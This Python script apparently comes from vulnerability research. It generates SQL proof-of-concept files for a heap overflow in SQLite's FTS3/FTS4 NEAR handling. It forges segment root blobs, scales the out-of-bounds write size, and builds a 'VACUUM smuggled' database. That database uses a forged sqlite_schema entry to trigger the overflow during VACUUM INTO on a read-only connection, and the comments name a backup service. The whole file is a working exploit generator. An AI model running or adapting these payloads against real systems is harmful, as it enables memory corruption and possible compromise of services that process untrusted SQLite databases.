#!/usr/bin/env python3
"""build_pocs.py <pocs_dir> [N ...]

Genere les PoC SQL du bug 49 (d829805113, FTS3/FTS4 NEAR, fts3PoslistMerge).
  - t21.sql   : test amont fts3corrupt5.test 2.1 (racine forgee de 99 o) -> debordement 1 o
  - t22.sql   : test amont fts3corrupt5.test 2.2 (racine forgee de 701 o) -> WRITE 323 o
  - t22_scale_<N>.sql : variante parametree (N octets de 0x07 dans chaque liste) ->
                        WRITE N+23 octets apres une region N+68 octets
  - mkvac22.sql : construit la base « VACUUM smuggled » (t2 FTS4 + vue pwn + ligne
                  sqlite_schema forgee) qui declenche le PoC 2.2 pendant
                  `VACUUM main INTO` sur une connexion READONLY (comme backupd).

Source des octets : SQLite upstream, test/fts3corrupt5.test au commit d829805113
(2026-12-18, bug 49 de Anthropic-20261216) ; format du noeud FTS3 : [nPrefix][nSuffix]
[suffixe][taille doclist varint][doclist]... ; varint FTS3 = groupes de 7 bits, poids
faible d'abord, bit 0x80 sur tous les octets sauf le dernier.
"""
import os
import sys

# --- test 2.1 (upstream, 99 o)
ROOT21 = (
    "000261612b019401070707f8ffffffffffffffff010506070808080408070507030605050703"
    "07060807060508070300000262622e0155050508070607080605060407070806030408070807"
    "0806040706080307050707080308080603030506060600"
)

# --- test 2.2 (upstream, 701 o) : reconstruit a partir des morceaux exacts
# Liste "aa" (doclist 343 o = en-tete 42 o + 300 x 0x07 + 0x00) ; liste "bb" idem (346 o).
D1_HEAD = bytes.fromhex(
    "019401070707f8ffffffffffffffff010506070808080408070507030605050703070608070605080703"
)
assert len(D1_HEAD) == 42, len(D1_HEAD)
D2_HEAD = bytes.fromhex(
    "015505050807060708060506040707080603040807080708060407060803070507070803080806030305060606"
)
assert len(D2_HEAD) == 45, len(D2_HEAD)


def fts3varint(v):
    out = bytearray()
    while True:
        c = v & 0x7F
        v >>= 7
        if v:
            out.append(c | 0x80)
        else:
            out.append(c)
            break
    return bytes(out)


def build_root21():
    return bytes.fromhex(ROOT21)


def build_root(n1=300, n2=300, fill=b"\x07"):
    """Racine forgee : terme 'aa' (doclist 42 + n1 + 1) et terme 'bb' (45 + n2 + 1)."""
    d1 = D1_HEAD + fill * n1 + b"\x00"
    d2 = D2_HEAD + fill * n2 + b"\x00"
    return b"\x00\x02aa" + fts3varint(len(d1)) + d1 + b"\x00\x02bb" + fts3varint(len(d2)) + d2


def sql_mem(root, fts="fts4", rowid=1, text="aa bb"):
    return (
        ".dbconfig defensive off\n"
        "CREATE VIRTUAL TABLE t2 USING %s(a);\n"
        "INSERT INTO t2(rowid, a) VALUES(%d, '%s');\n"
        "UPDATE t2_segdir SET root = x'%s';\n"
        "SELECT rowid FROM t2 WHERE t2 MATCH 'aa* NEAR bb*';\n"
    ) % (fts, rowid, text, root.hex())


def sql_vacuum(root):
    return (
        ".dbconfig defensive off\n"
        "CREATE VIRTUAL TABLE t2 USING fts4(a);\n"
        "INSERT INTO t2(rowid, a) VALUES(1, 'aa bb');\n"
        "UPDATE t2_segdir SET root = x'%s';\n"
        "CREATE VIEW pwn AS SELECT 1;\n"
        "PRAGMA writable_schema=ON;\n"
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) SELECT 'table','pwn',tbl_name,rootpage,"
        "'CREATE TABLE IF NOT EXISTS pwn AS SELECT rowid FROM t2 WHERE t2 MATCH ''aa* NEAR bb*''' "
        "FROM sqlite_schema WHERE name='t2_content';\n"
        "PRAGMA writable_schema=RESET;\n"
    ) % root.hex()


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    sizes = [int(x) for x in sys.argv[2:]] or [1000]
    os.makedirs(out, exist_ok=True)

    r21 = build_root21()
    assert len(r21) == 99, len(r21)
    r22 = build_root(300, 300)
    assert len(r22) == 701, len(r22)
    open(os.path.join(out, "t21.sql"), "w").write(sql_mem(r21))
    open(os.path.join(out, "t22.sql"), "w").write(sql_mem(r22))
    open(os.path.join(out, "t22_fts3.sql"), "w").write(sql_mem(r22, fts="fts3"))
    open(os.path.join(out, "mkvac22.sql"), "w").write(sql_vacuum(r22))
    for n in sizes:
        r = build_root(n, n)
        open(os.path.join(out, "t22_scale_%d.sql" % n), "w").write(sql_mem(r))
    print("pocs: t21.sql t22.sql t22_fts3.sql mkvac22.sql" + "".join(" t22_scale_%d.sql" % n for n in sizes))


if __name__ == "__main__":
    main()
